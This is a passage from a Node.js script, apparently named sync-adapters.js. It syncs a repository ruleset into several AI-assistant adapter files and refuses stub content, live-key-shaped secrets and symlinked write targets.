    'placeholder', 'lorem', 'wip', 'stub', 'stubs',
    'pending']);
  // Stub phrases raise the bar exactly like TODO: the
  // phrase words are already stub vocabulary, so one
  // substantive word beside the phrase is garnish
  // ("Under construction banana", "Stay tuned banana",
  // "Work in progress banana", "More details soon
  // banana" refuse; a stub head over real rules syncs
  // on the rules).
  const STUB_PHRASES = [
    ['under', 'construction'], ['stay', 'tuned'],
    ['work', 'in', 'progress'], ['more', 'details', 'soon'],
    ['more', 'details'], ['more', 'info', 'soon'],
    ['details', 'soon'], ['coming', 'soon'],
    ['watch', 'this', 'space'], ['to', 'be', 'announced'],
    ['to', 'be', 'determined'], ['to', 'be', 'written'],
    ['in', 'progress'], ['not', 'ready'], ['fill', 'in'],
  ];
  const phraseAt = (phrase, at) =>
    phrase.every((word, i) => lowered[at + i] === word);
  const leadingPhrase = STUB_PHRASES.some((phrase) =>
    phraseAt(phrase, 0));
  const mentionedPhrase = STUB_PHRASES.some((phrase) =>
    lowered.some((_, at) => phraseAt(phrase, at)));
  const trimmedBody = bodyText.trimStart();
  const cjkStubPresent = CJK_STUB_PHRASES.some((phrase) =>
    bodyText.includes(phrase));
  const leadingStub = STRONG_STUB.has(lowered[0]) ||
    lowered[0] === 'coming' || lowered[0] === 'draft' ||
    /^x{3,8}$/.test(lowered[0] || '') || leadingPhrase ||
    CJK_STUB_PHRASES.some((phrase) =>
      trimmedBody.startsWith(phrase));
  const mentionedStub = mentionedPhrase ||
    lowered.some((word) => STRONG_STUB.has(word)) ||
    lowered.some((word) => /^x{3,8}$/.test(word)) ||
    lowered.some((word, at) => word === 'coming' &&
      lowered[at + 1] === 'soon') ||
    cjkStubPresent;
  const requiredUnits = leadingStub ? 3 : mentionedStub ? 2 : 1;
  const substantive = substantiveUnits >= requiredUnits;
  if (repeated || bodyWords.length < MIN_BODY_WORDS ||
      bodyAlnum < MIN_BODY_ALNUM || !substantive) {
    throw new Error('content/ruleset.md is empty or not a ' +
      'substantive ruleset (needs meaningful body text beyond ' +
      'any heading); refusing to sync or report clean');
  }
  // A live-key-shaped line in the source would be propagated
  // verbatim into all seven adapters. Refuse, naming only the
  // count/kinds — never the value. Placeholder-shaped example
  // tokens (AKIA + X's, EXAMPLE/redacted spellings) are masked
  // before the scan, so documented examples sync while a
  // real-shaped key on the same line still refuses.
  const secretHits = scanLines('content/ruleset.md',
    body.split('\n').map((text, index) =>
      ({ line: index + 1, text: maskPlaceholderTokens(text) })))
    .filter((finding) => finding.check === 'live-key');
  if (secretHits.length > 0) {
    throw new Error('content/ruleset.md contains ' +
      secretHits.length + ' live-key-shaped value(s) (' +
      [...new Set(secretHits.map((hit) => hit.kind))].join(', ') +
      '); refusing to propagate them into the adapters');
  }
  const plans = TARGETS.map((target) => ({
    file: target.file,
    abs: path.join(root, target.file),
    next: target.wrap(body),
  }));
  if (checkOnly) {
    let drifted = false;
    for (const plan of plans) {
      let current = null;
      try {
        // A symlinked parent (.cursor -> elsewhere) must not let
        // check mode read the outside copy and call it in sync.
        assertNoSymlinkDirs(plan.abs, root);
        current = fs.lstatSync(plan.abs).isSymbolicLink()
          ? null : fs.readFileSync(plan.abs, 'utf8');
      } catch (_) { current = null; }
      if (current !== plan.next) {
        console.error('drift: ' + plan.file);
        drifted = true;
      }
    }
    return drifted;
  }
  // Pre-check every target before writing any: a symlinked target
  // or parent directory late in the list is refused before any
  // write. This is not atomicity: a write-time failure partway
  // through the loop can still leave earlier targets written —
  // re-running sync converges them. Guarded writes re-check at
  // write time.
  for (const plan of plans) {
    assertNoSymlinkDirs(plan.abs, root);
    let existing = null;
    try {
      existing = fs.lstatSync(plan.abs);
    } catch (error) {
      if (error.code !== 'ENOENT') throw error;
    }
    if (existing && existing.isSymbolicLink()) {
      throw new Error('refusing to replace a symbolic-link file: ' +
        plan.abs);
    }
    if (existing && !existing.isFile()) {
      throw new Error('output destination is not a regular file: ' +
        plan.abs);
    }
    plan.existed = Boolean(existing);
  }
  for (const plan of plans) {
    // Guarded: a committed symlink (AGENTS.md -> /elsewhere, or a
    // symlinked rules directory) must not redirect the sync write
    // outside the repo.
    // Adapters are public repo docs: newly created ones get
    // 0644, not the guarded writer's 0600 secret-file default
    // (existing files keep their mode).
    writeGuarded(plan.abs, plan.next,
      { force: true, root, mode: 0o644 });
    if (!plan.existed) {
      // Creation mode is masked by umask; set 0644 explicitly
      // on the file just written (re-checked, never a symlink).
      const written = fs.lstatSync(plan.abs);
      if (!written.isSymbolicLink() && written.isFile()) {
        fs.chmodSync(plan.abs, 0o644);
      }
    }
    console.log('wrote ' + plan.file);
  }
  return false;
}

function main(argv, root = ROOT) {
  // Unknown flags are usage-only: never echo flag text (it may
  // be secret-shaped; cliGate's duplicate error names the flag).
  if (argv.some((arg) => arg.startsWith('--') &&
      !['--check', '--help'].includes(arg.split('=')[0]))) {
    console.error('usage: sync-adapters.js [--check]');
    return 64;
  }
  const gated = cliGate(argv, {
    boolFlags: ['--check'],
  }, 'usage: sync-adapters.js [--check]');
  if (gated.exitCode !== undefined) return gated.exitCode;
  if (gated.args.some((arg) => arg !== '--check')) {
    console.error('usage: sync-adapters.js [--check]');
    return 64;
  }
  const checkOnly = gated.args.includes('--check');
  try {
    const drifted = sync(checkOnly, root);
    if (checkOnly && drifted) return 1;
    if (checkOnly) console.log('sync-adapters: ok');
    return 0;
  } catch (error) {
    // Clean one-line error, never an uncaught stack: a refused
    // sync is invalid input/state (64). A pre-check refusal
    // wrote nothing; a write-time failure may have written
    // earlier targets (re-run sync to converge).
    console.error('sync-adapters: ' + error.message);
    return 64;
  }
}

if (require.main === module) {
  process.exitCode = main(process.argv.slice(2));
}

module.exports = { sync, main, TARGETS };
